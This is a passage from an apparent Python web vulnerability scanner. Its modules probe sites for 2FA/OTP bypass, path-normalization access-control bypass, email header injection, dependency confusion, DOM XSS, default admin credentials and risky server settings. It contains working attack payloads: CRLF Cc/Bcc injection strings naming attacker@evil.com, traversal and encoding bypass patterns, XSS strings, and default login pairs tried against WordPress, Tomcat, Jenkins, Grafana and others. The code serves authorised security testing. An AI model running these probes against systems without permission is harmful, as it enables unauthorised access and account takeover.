        "/verify", "/verify-otp", "/confirm", "/validate",
        "/totp/verify", "/sms/verify", "/email/verify",
        "/api/2fa", "/api/otp", "/api/mfa",
    ]
    backup_endpoints = [
        "/backup-codes", "/recovery-codes", "/recovery",
        "/2fa/backup", "/mfa/backup", "/account/recovery",
    ]

    found_otp = []
    for ep in otp_endpoints:
        try:
            r = rget(base + ep, allow_redirects=False)
            if r.status_code not in (404, 410):
                found_otp.append(ep)
                vlog(f"OTP endpoint: {ep} → {r.status_code}")
        except Exception:
            pass

    # Check backup code endpoints
    for ep in backup_endpoints:
        try:
            r = rget(base + ep)
            if r.status_code == 200 and len(r.text) > 100:
                body = r.text.lower()
                if any(x in body for x in ["backup","recovery","code","token"]):
                    _add("2FA Backup Codes Exposed", "Critical",
                         "otp_bypass", base+ep, "A07:2021", "CWE-287",
                         "Backup/recovery codes endpoint accessible without authentication → "
                         "attacker can retrieve backup codes to bypass 2FA entirely.",
                         f"GET {ep} → 200 with backup code content",
                         9.1, f"Backup code endpoint: {ep}")
        except Exception:
            pass

    if not found_otp:
        info("No 2FA/OTP endpoints detected")
        _module_done("otp_bypass"); return

    good(f"OTP endpoints: {found_otp}")

    for ep in found_otp[:4]:
        ep_url = base + ep

        # Test 1: OTP rate limiting (10 rapid requests)
        otp_responses = []
        for code in ["000000","111111","123456","999999","000001","111110"]:
            try:
                r = rpost(ep_url, json={"otp": code, "code": code,
                                        "token": code, "totp": code})
                otp_responses.append(r.status_code)
            except Exception:
                pass
        # If all 6 attempts returned same non-429 status → no rate limiting
        if otp_responses and len(set(otp_responses)) <= 2 and 429 not in otp_responses:
            _add("2FA/OTP Missing Rate Limiting", "High",
                 "otp_bypass", ep_url, "A07:2021", "CWE-307",
                 "OTP endpoint allows rapid successive attempts without rate limiting → "
                 "brute-force attack on 6-digit OTP (1,000,000 combinations) is feasible.",
                 f"6 rapid POST attempts to {ep} → statuses: {otp_responses} (no 429)",
                 8.1, f"No rate limit on OTP at {ep}")

        # Test 2: Response manipulation probe (look for boolean fields)
        try:
            r = rpost(ep_url, json={"otp": "000000", "code": "000000"})
            body = r.text
            # Look for JSON response with false/fail that could be flipped
            try:
                resp_json = r.json()
                if isinstance(resp_json, dict):
                    bool_keys = [k for k,v in resp_json.items()
                                 if isinstance(v, bool) or str(v).lower() in ("false","true","0","1")]
                    if bool_keys:
                        _add("2FA Response Manipulation Vector", "High",
                             "otp_bypass", ep_url, "A07:2021", "CWE-287",
                             f"OTP response contains boolean field(s) {bool_keys} → "
                             "intercept and flip response value to bypass 2FA (e.g. false→true).",
                             f"POST {ep} 000000 → JSON keys with boolean: {bool_keys}",
                             8.1, f"Boolean OTP response fields: {bool_keys}")
            except Exception:
                pass
            # Check for redirect on wrong code (may allow redirect manipulation)
            if r.status_code in (301,302,303,307,308):
                loc = r.headers.get("Location","")
                _add("2FA Redirect on Wrong OTP", "Medium",
                     "otp_bypass", ep_url, "A07:2021", "CWE-287",
                     "Wrong OTP causes redirect instead of error — redirect destination "
                     "may be manipulable to bypass 2FA flow.",
                     f"Wrong OTP → {r.status_code} redirect to: {loc}",
                     5.4, f"OTP redirect: {loc}")
        except Exception:
            pass

        # Test 3: OTP reuse (same code twice → both accepted?)
        for test_otp in ["123456", "000000"]:
            resps = []
            for _ in range(2):
                try:
                    r = rpost(ep_url, json={"otp": test_otp, "code": test_otp})
                    resps.append((r.status_code, r.text[:200]))
                except Exception:
                    pass
            if len(resps) == 2 and resps[0][0] == resps[1][0] and resps[0][0] == 200:
                body0 = resps[0][1].lower()
                if any(x in body0 for x in ["valid","success","ok","true","verified"]):
                    _add("2FA/OTP Code Reuse Allowed", "High",
                         "otp_bypass", ep_url, "A07:2021", "CWE-287",
                         f"OTP code '{test_otp}' accepted on second submission → "
                         "OTP not invalidated after first use; replay attack possible.",
                         f"POST code={test_otp} twice → both returned 200 success",
                         7.5, f"OTP reuse: {test_otp}")

    _module_done("otp_bypass")


# ═══════════════════════════════════════════════════════════════
#  MODULE 44 — Path Normalization Attacks
# ═══════════════════════════════════════════════════════════════
def path_normalization_scan(url):
    if _module_skip("path_norm"): return
    section("MODULE 44 — Path Normalization Attacks","🛤️")
    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"

    # Protected paths to try to access via path confusion
    protected = ["/admin", "/administrator", "/manager", "/config",
                 "/api/admin", "/internal", "/debug", "/status",
                 "/actuator", "/phpinfo.php", "/server-status"]

    # Path normalization bypass payloads
    bypass_patterns = [
        # Double slash
        "//{}",
        # Path traversal prefix
        "/public/../{}",
        "/static/../{}",
        "/assets/../{}",
        "/img/../{}",
        # URL-encoded slash
        "/%2f{}",
        "/{}%2f",
        # Double encoding
        "/%252f{}",
        "/%2e%2e/{}",
        "/%2e/{}",
        # Unicode/overlong
        "/%c0%af{}",
        "/%ef%bc%8f{}",
        # Semicolon bypass (Java)
        "/;/{}",
        "/app;test/{}",
        # Dot-segment
        "/./{}",
        "/./{}/",
        # Backslash (Windows)
        "/{}\\",
        "/..%5c{}",
        # Null byte
        "/{}.php%00",
        "/{}.asp%00.txt",
    ]

    # First check if protected paths return non-200 normally
    blocked = []
    for ppath in protected[:6]:
        try:
            r = rget(base + ppath, allow_redirects=False)
            if r.status_code in (401, 403, 404, 302):
                blocked.append(ppath)
        except Exception:
            pass

    if not blocked:
        info("No blocked paths found to test normalization bypass")
        _module_done("path_norm"); return

    for ppath in blocked[:4]:
        clean_path = ppath.lstrip("/")
        for pattern in bypass_patterns:
            test_url = base + pattern.format(clean_path)
            try:
                r = rget(test_url, allow_redirects=False)
                if r.status_code == 200 and len(r.text) > 200:
                    body = r.text.lower()
                    if any(x in body for x in ["admin","config","debug","actuator","server",
                                                "dashboard","panel","management","phpinfo"]):
                        _add(f"Path Normalization Bypass — {pattern[:20]}", "High",
                             "path_norm", test_url, "A01:2021", "CWE-22",
                             f"Path normalization bypass '{pattern}' accessed protected resource '{ppath}' → "
                             "access control enforcement missing on normalized paths.",
                             f"GET {test_url} → 200 with protected content",
                             8.1, f"Bypass pattern '{pattern}' on {ppath}")
                        break
            except Exception:
                pass

    # Windows device name check
    win_devices = ["con", "prn", "aux", "nul", "com1", "lpt1"]
    for dev in win_devices:
        test_url = f"{base}/{dev}"
        try:
            r = rget(test_url, timeout=3)
            if r.status_code == 200 and r.elapsed.total_seconds() > 2.0:
                _add("Windows Device Name in Path (Potential DoS)", "Medium",
                     "path_norm", test_url, "A05:2021", "CWE-400",
                     f"Request to Windows device name '{dev}' causes delay → "
                     "server may be Windows-based; device name access can cause DoS.",
                     f"GET /{dev} → 200 with {r.elapsed.total_seconds():.1f}s delay",
                     5.4, f"Windows device: {dev}")
        except Exception:
            pass

    # Reverse proxy path confusion: /app/../target_path
    proxy_paths = ["/app", "/api", "/proxy", "/web", "/service"]
    for pp in proxy_paths[:3]:
        for ppath in blocked[:2]:
            confusion_url = f"{base}{pp}/..{ppath}"
            try:
                r = rget(confusion_url, allow_redirects=False)
                if r.status_code == 200 and len(r.text) > 200:
                    _add("Reverse Proxy Path Confusion", "High",
                         "path_norm", confusion_url, "A01:2021", "CWE-22",
                         f"Path {pp}/..{ppath} bypasses access control via reverse proxy path confusion → "
                         "proxy normalizes path differently from backend.",
                         f"GET {confusion_url} → 200",
                         7.5, f"Proxy confusion: {pp}/..{ppath}")
            except Exception:
                pass

    _module_done("path_norm")


# ═══════════════════════════════════════════════════════════════
#  MODULE 45 — Email Header Injection
# ═══════════════════════════════════════════════════════════════
def email_injection_scan(url):
    if _module_skip("email_inject"): return
    section("MODULE 45 — Email Header Injection","📧")

    # Find forms with email/name/subject/message fields
    email_forms = []
    contact_paths = [url, url.rstrip("/")+"/contact", url.rstrip("/")+"/contact-us",
                     url.rstrip("/")+"/feedback", url.rstrip("/")+"/support",
                     url.rstrip("/")+"/help", url.rstrip("/")+"/message",
                     url.rstrip("/")+"/email", url.rstrip("/")+"/mail"]

    for cpath in contact_paths[:5]:
        try:
            r = rget(cpath)
            if not BS4:
                break
            soup = BeautifulSoup(r.text, "html.parser")
            for form in soup.find_all("form"):
                action = form.get("action","")
                form_url = urljoin(url, action) if action else cpath
                fields = {}
                for inp in form.find_all(["input","textarea"]):
                    n = inp.get("name","")
                    t = inp.get("type","text")
                    if n and t not in ("submit","button","hidden","file","checkbox","radio"):
                        fields[n] = inp.get("value","test@example.com")
                        if t == "email" or any(x in n.lower() for x in ["email","mail"]):
                            fields[n] = "test@example.com"
                        elif any(x in n.lower() for x in ["name","first","last"]):
                            fields[n] = "TestUser"
                        elif any(x in n.lower() for x in ["subject","topic"]):
                            fields[n] = "Test Subject"
                        elif any(x in n.lower() for x in ["message","body","content","text"]):
                            fields[n] = "Test message body."
                if fields:
                    email_forms.append((form_url, fields))
        except Exception:
            pass

    if not email_forms:
        info("No email/contact forms found for injection testing")
        _module_done("email_inject"); return

    # CRLF / header injection payloads for email fields
    inject_payloads = [
        ("CRLF CC injection", "victim@example.com\r\nCc:attacker@evil.com"),
        ("CRLF BCC injection", "victim@example.com\r\nBcc:attacker@evil.com"),
        ("CRLF Subject injection", "victim@example.com\r\nSubject:Injected Subject"),
        ("Newline injection", "victim@example.com\nCc:attacker@evil.com"),
        ("CRLF From injection", "victim@example.com\r\nFrom:spoof@evil.com"),
        ("Multiple headers", "victim@example.com%0d%0aCc:a@b.com%0d%0aBcc:c@d.com"),
        ("SMTP command injection", "victim@example.com\r\nDATA\r\nSUBJECT:injected"),
    ]

    for form_url, fields in email_forms[:3]:
        # Find email-type fields
        email_fields = [n for n in fields
                       if any(x in n.lower() for x in ["email","mail","to","from","reply"])]
        subj_fields  = [n for n in fields
                       if any(x in n.lower() for x in ["subject","topic","title"])]
        test_fields  = email_fields or subj_fields or list(fields.keys())[:2]

        for field_name in test_fields[:2]:
            for payload_name, payload_val in inject_payloads[:4]:
                test_data = dict(fields)
                test_data[field_name] = payload_val
                try:
                    r = rpost(form_url, data=test_data)
                    body = r.text.lower()
                    # Success indicators (form accepted injection payload)
                    if r.status_code == 200 and any(
                        x in body for x in ["sent","thank","success","received","submitted",
                                            "message","delivered"]):
                        _add(f"Email Header Injection — {payload_name}", "High",
                             "email_inject", form_url, "A03:2021", "CWE-93",
                             f"Form field '{field_name}' accepted CRLF/header injection payload → "
                             "attacker can inject Cc/Bcc headers to redirect emails or perform spam relay.",
                             f"POST {form_url} field={field_name} val='{payload_val[:40]}' → success response",
                             7.5, f"{payload_name} via field: {field_name}")
                except Exception:
                    pass

    _module_done("email_inject")


# ═══════════════════════════════════════════════════════════════
#  MODULE 46 — Dependency Confusion
# ═══════════════════════════════════════════════════════════════
def dependency_confusion_scan(url):
    if _module_skip("dep_confusion"): return
    section("MODULE 46 — Dependency Confusion","📦")
    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    domain = parsed.hostname or ""

    # Collect package names from common manifest files
    manifest_paths = [
        "/package.json", "/package-lock.json", "/yarn.lock",
        "/requirements.txt", "/Pipfile", "/setup.py",
        "/composer.json", "/Gemfile", "/go.mod",
        "/pom.xml", "/build.gradle", "/.npmrc",
        "/npm-shrinkwrap.json",
    ]

    found_packages = []
    for mpath in manifest_paths:
        try:
            r = rget(base + mpath)
            if r.status_code != 200 or len(r.text) < 50:
                continue
            body = r.text
            vlog(f"Manifest found: {mpath}")

            # npm: extract @scope/name or plain name packages
            if "package.json" in mpath or "yarn.lock" in mpath:
                # Scoped packages: @company/pkg
                scoped = re.findall(r'"(@[a-z0-9_.-]+/[a-z0-9_.-]+)"', body)
                plain  = re.findall(r'"([a-z][a-z0-9_.-]{3,})":\s*"[\^~]?\d', body)
                found_packages.extend([("npm", p) for p in scoped + plain[:10]])

            # Python
            if "requirements.txt" in mpath or "Pipfile" in mpath:
                pkgs = re.findall(r'^([a-zA-Z][a-zA-Z0-9_.-]+)', body, re.MULTILINE)
                found_packages.extend([("pypi", p) for p in pkgs[:10]])

            # Look for internal package name patterns
            company_name = domain.split(".")[0] if domain else "company"
            internal_patterns = [
                rf'"{re.escape(company_name)}-\w+"',
                r'"internal-\w+"', r'"private-\w+"', r'"corp-\w+"',
                r'"@internal/\w+"', r'"@private/\w+"',
            ]
            for pat in internal_patterns:
                hits = re.findall(pat, body)
                if hits:
                    pkg_names = [h.strip('"') for h in hits]
                    _add("Dependency Confusion — Internal Package Names Exposed", "High",
                         "dep_confusion", base+mpath, "A06:2021", "CWE-427",
                         f"Package manifest exposes internal/private package names {pkg_names} → "
                         "attacker can publish a higher-versioned public package with same name to hijack installs.",
                         f"GET {mpath} → internal package names: {pkg_names}",
                         8.1, f"Internal packages in {mpath}: {pkg_names}")

        except Exception:
            pass

    if not found_packages:
        # Try to detect from page source (linked JS/CSS with version patterns)
        try:
            r = rget(url)
            js_refs = re.findall(r'src=["\']([^"\']+\.js)["\']', r.text)
            # Look for version-pinned CDN references that reveal package names
            cdn_pkgs = re.findall(r'(?:unpkg|jsdelivr|cdnjs)\.com/[^/]+/([a-z][a-z0-9_.-]+)@', r.text)
            if cdn_pkgs:
                good(f"CDN packages detected: {cdn_pkgs[:5]}")
                found_packages.extend([("npm", p) for p in cdn_pkgs[:5]])
        except Exception:
            pass

    if not found_packages:
        info("No package manifests or dependency info found")
        _module_done("dep_confusion"); return

    good(f"Packages found: {len(found_packages)} entries")

    # Check npm registry for scoped/private packages (public availability = squatting risk)
    checked = set()
    for pkg_type, pkg_name in found_packages[:15]:
        if pkg_name in checked or len(pkg_name) < 4:
            continue
        checked.add(pkg_name)

        # Check if name looks internal/private
        company_name = domain.split(".")[0] if domain else ""
        is_internal = any([
            company_name and company_name.lower() in pkg_name.lower(),
            pkg_name.startswith("@"),
            any(x in pkg_name.lower() for x in ["internal","private","corp","local","dev-"]),
        ])

        if pkg_type == "npm":
            try:
                r = rget(f"https://registry.npmjs.org/{quote(pkg_name)}",
                         headers={"Accept": "application/json"}, timeout=5)
                if r.status_code == 404 and is_internal:
                    _add(f"Dependency Confusion — npm Package '{pkg_name}' Not on Registry", "High",
                         "dep_confusion", url, "A06:2021", "CWE-427",
                         f"Internal npm package '{pkg_name}' not found on public registry → "
                         "attacker can publish package with same name and higher version to hijack installs.",
                         f"npm package '{pkg_name}' → registry 404 (claimable)",
                         8.1, f"Claimable npm package: {pkg_name}")
                elif r.status_code == 200 and is_internal:
                    try:
                        reg_data = r.json()
                        latest = reg_data.get("dist-tags",{}).get("latest","0.0.0")
                        _add(f"Dependency Confusion — Public Package Shadows Internal '{pkg_name}'", "Medium",
                             "dep_confusion", url, "A06:2021", "CWE-427",
                             f"Internal package '{pkg_name}' exists on public npm registry (v{latest}) → "
                             "if public version > internal version, installs may pull malicious public package.",
                             f"Internal pkg '{pkg_name}' found on npm registry at v{latest}",
                             6.1, f"Public shadow of internal package: {pkg_name}@{latest}")
                    except Exception:
                        pass
            except Exception:
                pass

    _module_done("dep_confusion")


# ═══════════════════════════════════════════════════════════════
#  MODULE 47 — DOM-based XSS (JavaScript Source/Sink Analysis)
# ═══════════════════════════════════════════════════════════════
def dom_xss_scan(url):
    if _module_skip("dom_xss"): return
    section("MODULE 47 — DOM-based XSS (Source/Sink Analysis)","🌐")

    # Dangerous sinks
    SINKS = [
        "innerHTML", "outerHTML", "document.write", "document.writeln",
        "eval(", "setTimeout(", "setInterval(", "Function(",
        "location.href", "location.assign", "location.replace",
        "window.location", "document.location",
        "insertAdjacentHTML", "$.html(", "$(", ".html(",
        "dangerouslySetInnerHTML",
    ]
    # Dangerous sources
    SOURCES = [
        "location.hash", "location.search", "location.href",
        "document.referrer", "document.URL", "document.documentURI",
        "window.name", "postMessage", "localStorage", "sessionStorage",
        "URLSearchParams", "history.pushState",
    ]

    # Pages to analyse: entry URL + discovered same-origin HTML endpoints, so DOM
    # sinks on linked pages (not only the entry page) are covered.
    _dom_pages = [url]
    try:
        _disc = discover_injectable(url)
        _dom_pages += _disc.get("pages", [])
        _dom_pages += [e for e, _ in _disc["get"]] + [f["url"] for f in _disc["forms"]]
        _dom_pages += list(globals().get("CRAWLED_URLS", set()))
    except Exception:
        pass
    _seen_pg, _pages = set(), []
    for _p in _dom_pages:
        _k = _p.split("#")[0]
        if _k not in _seen_pg:
            _seen_pg.add(_k); _pages.append(_p)
    _pages = _pages[:15]

    # Specific source→sink taint pairs (regex). When both sides appear in the
    # same script, attacker-controlled input can reach an execution sink.
    _TAINT_PAIRS = [
        (r'location\.hash', r'\.innerHTML\s*=|\.outerHTML\s*=|document\.write|insertAdjacentHTML|\.html\s*\('),
        (r'location\.search', r'\.innerHTML\s*=|document\.write|\.html\s*\(|eval\s*\('),
        (r'location\.href|document\.URL|document\.documentURI', r'\.innerHTML\s*=|document\.write|eval\s*\('),
        (r'document\.referrer', r'\.innerHTML\s*=|document\.write'),
        (r'window\.name', r'\.innerHTML\s*=|eval\s*\('),
        (r'URLSearchParams|[.\[]get\(', r'\.innerHTML\s*=|document\.write|\.html\s*\(|eval\s*\('),
        (r'postMessage|event\.data', r'\.innerHTML\s*=|eval\s*\(|document\.write'),
    ]
    def _dom_param(script):
        m = re.search(r'''(?:URLSearchParams[^;]*?\.get\(|getParameter\(|[?&])\s*['"]?([A-Za-z0-9_\-]{1,32})['"]?''', script)
        return m.group(1) if m else None

    js_urls = []
    for _page_url in _pages:
        try:
            page_src = rget(_page_url).text
        except Exception:
            continue
        inline_scripts = re.findall(r'<script[^>]*>(.*?)</script>', page_src, re.DOTALL | re.IGNORECASE)
        for script in inline_scripts[:12]:
            matched = None
            for src_pat, sink_pat in _TAINT_PAIRS:
                sm, km = re.search(src_pat, script, re.I), re.search(sink_pat, script, re.I)
                if sm and km:
                    matched = (sm.group(0), km.group(0)); break
            if matched:
                pname = _dom_param(script)
                via = f" via parameter '{pname}'" if pname else ""
                _add(f"DOM-based XSS — {matched[0]} → {matched[1].strip()}{via}", "High",
                     "dom_xss", _page_url, "A03:2021", "CWE-79",
                     f"Inline script passes attacker-controllable source '{matched[0]}'{via} into the "
                     f"client-side sink '{matched[1].strip()}', which executes markup/JS in the victim's "
                     "browser (no server-side reflection needed).",
                     f"source={matched[0]} sink={matched[1].strip()} param={pname}",
                     7.5, f"Source→Sink: {matched[0]} → {matched[1].strip()}")
            else:
                # Weaker signal: source and sink both present but not an obvious pair.
                found_sources = [s for s in SOURCES if s in script]
                found_sinks   = [s for s in SINKS if s in script]
                if found_sources and found_sinks:
                    _add("DOM XSS — Inline Script Source/Sink Present (review)", "Medium",
                         "dom_xss", _page_url, "A03:2021", "CWE-79",
                         f"Inline script contains dangerous sources {found_sources} and sinks {found_sinks}; "
                         "verify whether the source flows to the sink.",
                         f"Inline script: sources={found_sources}, sinks={found_sinks}",
                         5.5, f"Source/Sink: {found_sources[0]} + {found_sinks[0]}")

        # Collect external JS URLs
        js_srcs = re.findall(r'<script[^>]+src=["\']([^"\']+\.js(?:\?[^"\']*)?)["\']',
                             page_src, re.IGNORECASE)
        for src in js_srcs[:20]:
            full_url = urljoin(_page_url, src)
            if urlparse(full_url).netloc == urlparse(url).netloc and full_url not in js_urls:
                js_urls.append(full_url)

    # Analyze each same-origin JS file
    for js_url in js_urls[:10]:
        try:
            r = rget(js_url)
            script = r.text

            found_sources = [s for s in SOURCES if s in script]
            found_sinks   = [s for s in SINKS if s in script]

            if found_sources and found_sinks:
                # Check for common DOM XSS patterns
                patterns = [
                    # location.hash → innerHTML
                    (r'location\.hash', r'innerHTML\s*='),
                    (r'location\.search', r'document\.write\('),
                    (r'location\.href', r'eval\('),
                    (r'document\.referrer', r'innerHTML\s*='),
                    (r'postMessage', r'innerHTML\s*='),
                    (r'window\.name', r'innerHTML\s*='),
                    (r'URLSearchParams', r'innerHTML\s*='),
                    (r'location\.hash', r'location\.href\s*='),
                ]
                for src_pat, sink_pat in patterns:
                    if re.search(src_pat, script) and re.search(sink_pat, script):
                        src_match  = re.search(src_pat, script).group(0)
                        sink_match = re.search(sink_pat, script).group(0)
                        _add(f"DOM XSS — {src_match} → {sink_match[:20]}", "High",
                             "dom_xss", js_url, "A03:2021", "CWE-79",
                             f"JavaScript file contains DOM XSS pattern: source '{src_match}' "
                             f"flows to sink '{sink_match.strip()}' → attacker controls source to inject payload.",
                             f"JS: {js_url.split('/')[-1]}: {src_match} → {sink_match.strip()}",
                             7.5, f"DOM XSS: {src_match} → {sink_match.strip()}")
                        break  # one finding per file

                # hash-based payloads to test DOM XSS
                test_hashes = [
                    "#<img src=x onerror=alert(1)>",
                    "#javascript:alert(1)",
                    "#\"><script>alert(1)</script>",
                ]
                for h in test_hashes[:2]:
                    test_url_hash = url + h
                    try:
                        r2 = rget(test_url_hash)
                        if "alert(1)" in r2.text or "onerror" in r2.text:
                            _add("DOM XSS — Hash Payload Reflected Server-Side", "High",
                                 "dom_xss", test_url_hash, "A03:2021", "CWE-79",
                                 "URL fragment XSS payload reflected in server response (unusual) → "
                                 "server-side processing of hash enables DOM XSS via server reflection.",
                                 f"GET {url}{h} → payload in response body",
                                 7.5, "Hash payload server-reflected")
                    except Exception:
                        pass

            elif found_sinks:
                # Sinks present but no obvious sources — log as info
                vlog(f"JS sinks in {js_url.split('/')[-1]}: {found_sinks[:3]}")

        except Exception:
            pass

    # Test postMessage handler
    try:
        r = rget(url)
        if "addEventListener" in r.text and "message" in r.text:
            # Check if message data used in dangerous sink
            post_msg_sinks = re.findall(
                r'addEventListener\(["\']message["\'].*?(?:innerHTML|eval|write|location)',
                r.text, re.DOTALL)
            if post_msg_sinks:
                _add("DOM XSS — postMessage Handler with Dangerous Sink", "High",
                     "dom_xss", url, "A03:2021", "CWE-79",
                     "Page listens to 'message' event and passes data to dangerous sink → "
                     "Cross-Origin postMessage DOM XSS if origin not validated.",
                     f"addEventListener('message') → sink: {str(post_msg_sinks[0])[:60]}",
                     7.5, "postMessage → dangerous sink")
    except Exception:
        pass

    _module_done("dom_xss")


# ═══ MODULE 54 — DEFAULT CREDENTIALS SCANNER ════════════════════
def default_creds_scan(url):
    if _module_skip("default_creds"): info("Skipping Default Creds (already done)"); return
    section("MODULE 54 — DEFAULT CREDENTIALS SCANNER","🔑")

    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"

    # (path, method, cred_pairs, success_indicator, app_name)
    TARGETS = [
        # WordPress
        ("/wp-login.php", "POST",
         [("log=admin&pwd=admin&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F&testcookie=1",
           "admin", "admin"),
          ("log=admin&pwd=password&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F&testcookie=1",
           "admin", "password"),
          ("log=admin&pwd=123456&wp-submit=Log+In&redirect_to=%2Fwp-admin%2F&testcookie=1",
           "admin", "123456")],
         ["Dashboard", "wp-admin", "Howdy"], "WordPress"),

        # Apache Tomcat Manager
        ("/manager/html", "BASIC",
         [("tomcat", "tomcat"), ("admin", "admin"), ("admin", "s3cret"),
          ("tomcat", "s3cret"), ("admin", "password"), ("manager", "manager")],
         ["Tomcat Web Application Manager", "Applications"], "Apache Tomcat"),

        # Jenkins — probe /login (200/302), POST to /j_spring_security_check
        ("/login", "JENKINS",
         [("j_username=admin&j_password=admin&from=%2F&Submit=Sign+in",
           "admin", "admin"),
          ("j_username=admin&j_password=password&from=%2F&Submit=Sign+in",
           "admin", "password")],
         ["Dashboard", "Jenkins", "Build History"], "Jenkins"),

        # Grafana — uses JSON API, not form POST
        ("/api/login", "JSON",
         [('{"user":"admin","password":"admin"}', "admin", "admin"),
          ('{"user":"admin","password":"grafana"}', "admin", "grafana"),
          ('{"user":"admin","password":"Admin1234!"}', "admin", "Admin1234!")],
         ["\"message\":\"Logged in\"", "tokenId", "grafana_session"], "Grafana"),

        # phpMyAdmin — presence detection only (empty indicators = presence-only mode)
        # Post-login content (pma_navigation etc.) checked separately to avoid false positives
        ("/phpmyadmin/", "GET", [], [], "phpMyAdmin"),
        ("/phpmyadmin/index.php", "GET", [], [], "phpMyAdmin"),

        # Joomla
        ("/administrator/", "POST",
         [("username=admin&passwd=admin&option=com_login&task=login",
           "admin", "admin")],
         ["Joomla", "Control Panel", "mod_login"], "Joomla"),

        # Webmin
        ("/session_login.cgi", "POST",
         [("user=root&pass=root", "root", "root"),
          ("user=admin&pass=admin", "admin", "admin")],
         ["Webmin", "index.cgi", "System Information"], "Webmin"),

        # cPanel
        ("/login/?login_only=1", "POST",
         [("user=admin&pass=admin", "admin", "admin")],
         ["cPanel", "WHM", "cpanel_session"], "cPanel"),
    ]

    found_any = False

    for path, method, creds, indicators, app_name in TARGETS:
        target_url = base + path

        # Probe: check if path exists. For POST/JSON/BASIC targets a GET probe may return
        # 302 (redirect to login) or 405 (Method Not Allowed) — both mean the path exists.
        # Allow 200, 302, 401, 403, 405 as "path exists" signals.
        try:
            probe = rget(target_url, timeout=TIMEOUT, allow_redirects=False)
            if probe.status_code not in (200, 302, 301, 401, 403, 405):
                continue   # path doesn't exist on this server (404, 500, etc.)
        except Exception:
            continue

        if method == "GET":
            # For GET probes, re-fetch with redirects to get actual content
            try:
                probe = rget(target_url, timeout=TIMEOUT, allow_redirects=True)
            except Exception:
                continue
            # For empty indicators list — just detect presence (e.g. phpMyAdmin login page)
            if not indicators:
                # phpMyAdmin detected — report presence, cannot test no-auth without false positive
                PMA_LOGIN_INDICATORS = ["phpmyadmin", "pma_username", "pmalogo"]
                if any(ind in probe.text.lower() for ind in PMA_LOGIN_INDICATORS):
                    info(f"{app_name} detected at {path} — manual auth test recommended")
                    add("default_creds", {
                        "severity": "Info",
                        "title": f"{app_name} Admin Panel Detected at {path}",
                        "description": f"{app_name} login interface found at {target_url}. Automated credential testing skipped to avoid false positives — test manually.",
                        "recommendation": f"Ensure {app_name} requires strong credentials. Restrict access by IP. Disable {app_name} in production if not needed.",
                        "url": target_url,
                    })
                continue
            # Check if already accessible (no auth required) — post-login indicators only
            if any(ind.lower() in probe.text.lower() for ind in indicators):
                vuln(f"{app_name} admin panel accessible without authentication: {path}", "Critical")
                add("default_creds", {
                    "severity": "Critical",
                    "title": f"{app_name} Admin Panel Exposed (No Auth)",
                    "description": f"{app_name} administration interface at {target_url} is accessible without any authentication.",
                    "recommendation": f"Restrict access to {path} via IP whitelist or require authentication.",
                    "url": target_url,
                })
                found_any = True
            continue

        if method == "BASIC":
            for user, passwd in creds:
                try:
                    r = _sess.get(target_url, auth=(user, passwd), timeout=TIMEOUT)
                    if r.status_code == 200 and any(ind.lower() in r.text.lower() for ind in indicators):
                        vuln(f"{app_name} default credentials valid: {user}:{passwd}", "Critical")
                        add("default_creds", {
                            "severity": "Critical",
                            "title": f"{app_name} Default Credentials Work ({user}:{passwd})",
                            "description": f"HTTP Basic Auth at {target_url} accepted default credentials {user}:{passwd}.",
                            "recommendation": "Immediately change default credentials. Restrict admin path by IP. Disable remote management if not needed.",
                            "url": target_url,
                        })
                        found_any = True
                        break
                except Exception:
                    pass
            continue

        if method in ("POST", "JSON", "JENKINS"):
            for payload, user, passwd in creds:
                try:
                    if method == "JSON":
                        r = _sess.post(
                            target_url,
                            data=payload,
                            headers={"Content-Type": "application/json",
                                     "User-Agent": UA},
                            timeout=TIMEOUT,
                            allow_redirects=True,
                        )
                    elif method == "JENKINS":
                        # Jenkins: probe path is /login but POST target is the action URL
                        jenkins_post = base + "/j_spring_security_check"
                        r = _sess.post(
                            jenkins_post,
                            data=payload,
                            headers={"Content-Type": "application/x-www-form-urlencoded",
                                     "User-Agent": UA,
                                     "Referer": base + "/login"},
                            timeout=TIMEOUT,
                            allow_redirects=True,
                        )
                    else:
                        r = _sess.post(
                            target_url,
                            data=payload,
                            headers={"Content-Type": "application/x-www-form-urlencoded",
                                     "User-Agent": UA},
                            timeout=TIMEOUT,
                            allow_redirects=True,
                        )
                    # Success = we landed on a dashboard indicator
                    if any(ind.lower() in r.text.lower() for ind in indicators):
                        # Also confirm it's not the login page itself
                        if "invalid" not in r.text.lower() and "incorrect" not in r.text.lower():
                            vuln(f"{app_name} default credentials valid: {user}:{passwd} at {path}", "Critical")
                            add("default_creds", {
                                "severity": "Critical",
                                "title": f"{app_name} Default Credentials Work ({user}:{passwd})",
                                "description": f"Login at {target_url} accepted default credentials {user}:{passwd} and returned admin dashboard indicators.",
                                "recommendation": "Immediately change default credentials. Enable account lockout. Restrict admin paths by IP address.",
                                "url": target_url,
                            })
                            found_any = True
                            break
                except Exception:
                    pass

    if not found_any:
        good("No default credentials accepted on common admin panels")
    _module_done("default_creds")


# ═══ MODULE 55 — SERVER HARDENING & CGI SCAN ════════════════════
def server_hardening_scan(url):
    if _module_skip("srv_hardening"): info("Skipping Server Hardening (already done)"); return
    section("MODULE 55 — SERVER HARDENING & CGI SCAN","🔩")

    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"

    # 1. WebDAV detection
    try:
        r_opt = _sess.request("OPTIONS", url, timeout=TIMEOUT,
                              headers={"User-Agent": UA})
        allow = r_opt.headers.get("Allow","") + r_opt.headers.get("DAV","")
        if "PROPFIND" in allow or "DAV" in allow or r_opt.headers.get("DAV"):
            vuln("WebDAV enabled — file operations may be possible", "High")
            add("srv_hardening", {
                "severity": "High",
                "title": "WebDAV Enabled",
                "description": "WebDAV is enabled on this server. Attackers may browse the directory structure, upload files, or overwrite existing files.",
                "recommendation": "Disable WebDAV unless explicitly required. Restrict with IP-based ACL if needed.",
                "url": url,
            })
        # PUT method check
        if "PUT" in allow:
            vuln("HTTP PUT method enabled — arbitrary file upload possible", "Critical")
            add("srv_hardening", {
                "severity": "Critical",
                "title": "HTTP PUT Method Enabled",
                "description": "The server allows HTTP PUT requests which may allow attackers to upload arbitrary files including web shells.",
                "recommendation": "Disable PUT method in web server configuration unless required by application logic.",
                "url": url,
            })
    except Exception: pass

    # 2. PHP info pages
    PHP_INFO_PATHS = [
